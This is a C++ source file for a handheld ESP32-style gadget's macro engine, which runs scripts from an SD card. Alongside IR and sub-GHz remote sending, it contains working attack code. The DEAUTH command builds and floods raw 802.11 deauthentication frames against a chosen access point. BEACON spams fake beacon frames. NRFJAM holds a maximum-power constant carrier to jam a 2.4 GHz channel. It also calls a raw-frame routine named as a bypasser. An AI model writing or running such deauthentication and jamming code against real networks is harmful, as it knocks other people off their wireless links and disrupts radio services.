// macro.cpp — Macro / Script engine (DEMRCAN2).
// Runs simple IR + timing macros from SD /macros/*.txt. On entry the /macros
// folder is auto-created so you can drop scripts in.
//
// Commands (one per line, '#' or ';' = comment):
//   DELAY  <ms>
//   LOG    <text>
//   REPEAT <n>                                    (whole-script repeat; put at top)
//   IRSEND <NEC|SAMSUNG|SONY|RC5|RC6|PANASONIC|JVC> <hex> [<bits>]
//   WIFICH <1..14>                                (set WiFi channel)
//   DEAUTH <AA:BB:CC:DD:EE:FF> <ms>               (broadcast deauth an AP)
//   BEACON <ssid> <ms>                            (beacon spam)
//   SUBSEND <freqMHz> <proto> <hexval> [<bits>]   (CC1101 OOK  — needs CC1101)
//   NRFJAM <ch> <ms>                              (NRF24 carrier jam — needs NRF24)

#include "config.h"
#include "icon.h"
#include "shared.h"
#include "fxui.h"
#include "fx.h"
#include <SD.h>
#include <IRsend.h>
#include <WiFi.h>
#include "esp_wifi.h"

// project's raw 802.11 frame sender (shared with the WiFi features)
namespace Deauther { extern void wsl_bypasser_send_raw_frame(const uint8_t* frame, int size); }

#define M_TXT  UI_TEXT
#define M_GRN  GREEN
#define M_ORA  ORANGE
#define M_RED  RED
#define M_GRY  GRAY

namespace {

const char* DIR = "/macros";
IRsend macroIr(IR_TX_PIN);

const int  MAXF = 40;
String names[MAXF];
int     nFiles = 0, sel = 0, viewTop = 0;
bool    listFrame = false, running = false;

inline bool leave() { return isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed(); }

bool ensureDir() {
  restoreSdAfterSharedSpi();
  if (!SD.exists(DIR)) return SD.mkdir(DIR);
  return true;
}
void scan() {
  nFiles = 0; sel = 0; viewTop = 0;
  if (!ensureDir()) return;
  File d = SD.open(DIR);
  if (!d) return;
  for (;;) {
    File f = d.openNextFile();
    if (!f) break;
    if (!f.isDirectory()) {
      String nm = f.name();
      int sl = nm.lastIndexOf('/'); if (sl >= 0) nm = nm.substring(sl + 1);
      String ext = nm.substring(nm.lastIndexOf('.') + 1); ext.toLowerCase();
      if (ext == "txt" && nFiles < MAXF) names[nFiles++] = nm;
    }
    f.close();
  }
  d.close();
}

uint64_t parseHex(const String& s) {
  uint64_t v = 0;
  String t = s; t.trim();
  int i = 0;
  if (t.startsWith("0x") || t.startsWith("0X")) i = 2;
  for (; i < (int)t.length(); i++) {
    char c = t[i]; uint8_t d;
    if (c >= '0' && c <= '9') d = c - '0';
    else if (c >= 'a' && c <= 'f') d = c - 'a' + 10;
    else if (c >= 'A' && c <= 'F') d = c - 'A' + 10;
    else continue;
    v = (v << 4) | d;
  }
  return v;
}

void sendIr(const String& proto, uint64_t data, uint16_t bits) {
  String p = proto; p.toUpperCase();
  if      (p == "NEC")       macroIr.sendNEC(data, bits ? bits : 32);
  else if (p == "SAMSUNG")   macroIr.sendSAMSUNG(data, bits ? bits : 32);
  else if (p == "SONY")      macroIr.sendSony(data, bits ? bits : 12);
  else if (p == "RC5")       macroIr.sendRC5(data, bits ? bits : 13);
  else if (p == "RC6")       macroIr.sendRC6(data, bits ? bits : 20);
  else if (p == "PANASONIC") macroIr.sendPanasonic(data >> 32, (uint32_t)data);
  else if (p == "JVC")       macroIr.sendJVC(data, bits ? bits : 16, 2);
}

// ── radio state (shared SPI; one radio active at a time) ──
RCSwitch macroSw = RCSwitch();
RF24     macroRf(CE_PIN_1, CSN_PIN_1, 16000000);

bool parseMac(const String& s, uint8_t* mac) {
  int n = 0;
  for (int i = 0; i < (int)s.length() && n < 6; ) {
    while (i < (int)s.length() && (s[i] == ':' || s[i] == '-' || s[i] == ' ')) i++;
    int v = 0, d = 0;
    while (i < (int)s.length() && isHexadecimalDigit(s[i]) && d < 2) {
      char c = s[i++]; uint8_t hv;
      if (c <= '9') hv = c - '0'; else hv = (c | 0x20) - 'a' + 10;
      v = (v << 4) | hv; d++;
    }
    if (d == 0) break;
    mac[n++] = (uint8_t)v;
  }
  return n == 6;
}

// WiFi: broadcast-deauth a BSSID for ms milliseconds
void macroDeauth(const uint8_t* bssid, long ms) {
  WiFi.mode(WIFI_AP);
  uint8_t f[26] = {0xC0, 0x00, 0x00, 0x00,
                   0xFF,0xFF,0xFF,0xFF,0xFF,0xFF, 0,0,0,0,0,0, 0,0,0,0,0,0,
                   0x00, 0x00, 0x07, 0x00};
  memcpy(f + 10, bssid, 6);
  memcpy(f + 16, bssid, 6);
  uint32_t t0 = millis();
  while (millis() - t0 < (uint32_t)ms) {
    if (leave()) break;
    Deauther::wsl_bypasser_send_raw_frame(f, 26);
    delay(2);
  }
}

// WiFi: spam a named beacon for ms milliseconds
void macroBeacon(const char* ssid, long ms) {
  WiFi.mode(WIFI_AP);
  uint8_t slen = strlen(ssid); if (slen > 32) slen = 32;
  uint32_t t0 = millis();
  while (millis() - t0 < (uint32_t)ms) {
    if (leave()) break;
    uint8_t pkt[128]; int idx = 0;
    uint8_t hdr[] = {0x80,0x00,0x00,0x00, 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
                     0xDE,0xAD,0xBE,0xEF,0x00,(uint8_t)random(256),
                     0xDE,0xAD,0xBE,0xEF,0x00,(uint8_t)random(256), 0x00,0x00};
    memcpy(pkt, hdr, sizeof(hdr)); idx = sizeof(hdr);
    uint8_t fixed[] = {0,0,0,0,0,0,0,0, 0x64,0x00, 0x01,0x04};
    memcpy(pkt + idx, fixed, sizeof(fixed)); idx += sizeof(fixed);
    pkt[idx++] = 0x00; pkt[idx++] = slen; memcpy(pkt + idx, ssid, slen); idx += slen;
    uint8_t rates[] = {0x01,0x08,0x82,0x84,0x8b,0x96,0x24,0x30,0x48,0x6c};
    memcpy(pkt + idx, rates, sizeof(rates)); idx += sizeof(rates);
    pkt[idx++] = 0x03; pkt[idx++] = 0x01; pkt[idx++] = 0x01;   // DS = ch1
    Deauther::wsl_bypasser_send_raw_frame(pkt, idx);
    delay(10);
  }
}

// SubGHz: OOK transmit via CC1101 + RCSwitch
void macroSubSend(double mhz, int proto, unsigned long val, int bits) {
  ELECHOUSE_cc1101.setSpiPin(CC1101_SCK, CC1101_MISO, CC1101_MOSI, CC1101_CS);
  ELECHOUSE_cc1101.setGDO(CC1101_GDO0, CC1101_GDO2);
  ELECHOUSE_cc1101.Init();
  ELECHOUSE_cc1101.setCCMode(0);
  ELECHOUSE_cc1101.setModulation(2);
  ELECHOUSE_cc1101.setMHZ(mhz);
  ELECHOUSE_cc1101.setPA(12);
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  macroSw.enableTransmit(SUBGHZ_TX_PIN);
  macroSw.setProtocol(proto ? proto : 1);
  macroSw.setRepeatTransmit(8);
  ELECHOUSE_cc1101.SetTx();
  macroSw.send(val, bits ? bits : 24);
  ELECHOUSE_cc1101.setSidle();
  macroSw.disableTransmit();
}

// 2.4GHz: NRF24 constant-carrier jam on a channel for ms
void macroNrfJam(int ch, long ms) {
  macroRf.begin();
  macroRf.setAutoAck(false);
  macroRf.stopListening();
  macroRf.setRetries(0, 0);
  macroRf.setPALevel(RF24_PA_MAX);
  macroRf.setDataRate(RF24_2MBPS);
  macroRf.startConstCarrier(RF24_PA_MAX, ch);
  uint32_t t0 = millis();
  while (millis() - t0 < (uint32_t)ms) { if (leave()) break; delay(5); }
  macroRf.stopConstCarrier();
  macroRf.powerDown();
}

// returns false if the user asked to leave mid-run
bool runScript(const String& nm) {
  restoreSdAfterSharedSpi();
  String path = String(DIR) + "/" + nm;
  int repeat = 1;
  // first pass: find REPEAT
  {
    File f = SD.open(path, FILE_READ);
    if (f) {
      while (f.available()) {
        String ln = f.readStringUntil('\n'); ln.trim();
        if (ln.startsWith("REPEAT") || ln.startsWith("repeat")) {
          repeat = ln.substring(6).toInt(); if (repeat < 1) repeat = 1;
          break;
        }
      }
      f.close();
    }
  }
  macroIr.begin();
  for (int rep = 0; rep < repeat; rep++) {
    File f = SD.open(path, FILE_READ);
    if (!f) { Fx::termLine("[-] open failed", M_RED); return true; }
    while (f.available()) {
      if (leave()) { f.close(); return false; }
      String ln = f.readStringUntil('\n'); ln.trim();
      if (ln.length() == 0 || ln[0] == '#' || ln[0] == ';') continue;
      int sp = ln.indexOf(' ');
      String cmd = (sp < 0) ? ln : ln.substring(0, sp);
      String arg = (sp < 0) ? ""  : ln.substring(sp + 1);
      cmd.toUpperCase();
      if (cmd == "DELAY") {
        long ms = arg.toInt();
        char l[32]; snprintf(l, sizeof(l), "[*] delay %ld ms", ms); Fx::termLine(l, M_GRY);
        uint32_t t0 = millis();
        while (millis() - t0 < (uint32_t)ms) { if (leave()) { f.close(); return false; } delay(5); }
      } else if (cmd == "IRSEND") {
        int s1 = arg.indexOf(' ');
        String proto = (s1 < 0) ? arg : arg.substring(0, s1);
        String rest = (s1 < 0) ? ""  : arg.substring(s1 + 1);
        rest.trim();
        int s2 = rest.indexOf(' ');
        String hex = (s2 < 0) ? rest : rest.substring(0, s2);
        uint16_t bits = (s2 < 0) ? 0 : (uint16_t)rest.substring(s2 + 1).toInt();
        sendIr(proto, parseHex(hex), bits);
        char l[48]; snprintf(l, sizeof(l), "[>] IR %s %s", proto.c_str(), hex.c_str());
        Fx::termLine(l, M_GRN);
      } else if (cmd == "WIFICH") {
        int ch = arg.toInt(); if (ch < 1) ch = 1; if (ch > 14) ch = 14;
        WiFi.mode(WIFI_AP);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        char l[28]; snprintf(l, sizeof(l), "[>] wifi ch %d", ch); Fx::termLine(l, M_GRN);
      } else if (cmd == "DEAUTH") {
        int sp2 = arg.indexOf(' ');
        String mac = (sp2 < 0) ? arg : arg.substring(0, sp2);
        long ms = (sp2 < 0) ? 3000 : arg.substring(sp2 + 1).toInt();
        uint8_t bssid[6];
        if (parseMac(mac, bssid)) {
          Fx::termLine(String("[>] deauth ") + mac, M_RED);
          macroDeauth(bssid, ms);
        } else Fx::termLine("[-] bad MAC", M_RED);
      } else if (cmd == "BEACON") {
        int sp2 = arg.lastIndexOf(' ');
        String ssid = arg; long ms = 4000;
        if (sp2 > 0 && arg.substring(sp2 + 1).toInt() > 0) {
          ssid = arg.substring(0, sp2); ms = arg.substring(sp2 + 1).toInt();
        }
        Fx::termLine(String("[>] beacon ") + ssid, M_GRN);
        macroBeacon(ssid.c_str(), ms);
      } else if (cmd == "SUBSEND") {
        // SUBSEND <freqMHz> <proto> <hexval> [bits]
        float fr = arg.toFloat();
        int a1 = arg.indexOf(' ');
        String rest = (a1 < 0) ? "" : arg.substring(a1 + 1); rest.trim();
        int proto = rest.toInt();
        int a2 = rest.indexOf(' ');
        String rest2 = (a2 < 0) ? "" : rest.substring(a2 + 1); rest2.trim();
        int a3 = rest2.indexOf(' ');
        String hx = (a3 < 0) ? rest2 : rest2.substring(0, a3);
        int bits = (a3 < 0) ? 24 : rest2.substring(a3 + 1).toInt();
        macroSubSend(fr, proto, (unsigned long)parseHex(hx), bits);
        char l[44]; snprintf(l, sizeof(l), "[>] sub %.3f P%d", fr, proto); Fx::termLine(l, M_GRN);
      } else if (cmd == "NRFJAM") {
        int a1 = arg.indexOf(' ');
        int ch = arg.toInt();
        long ms = (a1 < 0) ? 3000 : arg.substring(a1 + 1).toInt();
        char l[32]; snprintf(l, sizeof(l), "[>] nrf jam ch%d", ch); Fx::termLine(l, M_ORA);
        macroNrfJam(ch, ms);
      } else if (cmd == "LOG") {
        Fx::termLine(String("    ") + arg, M_TXT);
      } else if (cmd == "REPEAT") {
        // handled in first pass
      } else {
        Fx::termLine(String("[?] ") + cmd, M_ORA);
      }
      delay(4);
    }
    f.close();
  }
  Fx::termLine("[+] macro done. LEFT=back", M_GRN);
  return true;
}

void drawList() {
  Fx::header("Macro Engine", true, M_GRN);
  Fx::leftText(DIR, 56, M_GRY);
  const int rowH = 20, top = 70;
  int rows = (Fx::bottom() - top) / rowH; if (rows < 1) rows = 1;
  if (nFiles == 0) {
    Fx::leftText("no .txt in /macros", top + 10, M_ORA);
    Fx::nav(nullptr, nullptr, "Exit", nullptr, "Rescan");
    return;
  }
  if (sel < viewTop) viewTop = sel;
  if (sel >= viewTop + rows) viewTop = sel - rows + 1;
  tft.setTextFont(1); tft.setTextSize(1);
  for (int r = 0; r < rows; r++) {
    int i = viewTop + r, y = top + r * rowH;
    tft.fillRect(0, y, 240, rowH, BLACK);
    if (i >= nFiles) continue;
    bool s = (i == sel);
    char nm[30]; strncpy(nm, names[i].c_str(), 29); nm[29] = 0;
    tft.setCursor(4, y); tft.setTextColor(s ? M_ORA : M_TXT, BLACK);
    tft.print(s ? "> " : "  "); tft.print(nm);
  }
  Fx::nav(nullptr, "Down", "Exit", "Up", "Run");
}

}  // namespace

namespace MacroRun {

void setup() {
  feature_exit_requested = false;
  setTouchButtonInputEnabled(true);
  scan(); listFrame = false; running = false;
}

void loop() {
  maintainTouchNavBar();
  if (!running) {
    if (!listFrame) { drawList(); listFrame = true; }
    if (isButtonPressedEdge(BTN_UP))   { if (sel > 0) { sel--; listFrame = false; } }
    if (isButtonPressedEdge(BTN_DOWN)) { if (sel < nFiles - 1) { sel++; listFrame = false; } }
    if (isButtonPressedEdge(BTN_RIGHT)) {
      if (nFiles == 0) { scan(); listFrame = false; }
      else {
        running = true;
        Fx::header("Macro: run", false, M_ORA);
        Fx::leftText(names[sel].c_str(), 44, M_TXT);
        Fx::termReset(60);
        Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
        runScript(names[sel]);
      }
    }
    if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
    delay(12);
  } else {
    if (isButtonPressedEdge(BTN_LEFT)) { running = false; listFrame = false; }
    if (featureExitButtonPressed()) feature_exit_requested = true;
    delay(12);
  }
}

void exit() {
  macroRf.powerDown();
  ELECHOUSE_cc1101.setSidle();
  WiFi.mode(WIFI_OFF);
  restoreSdAfterSharedSpi();
}

}  // namespace MacroRun
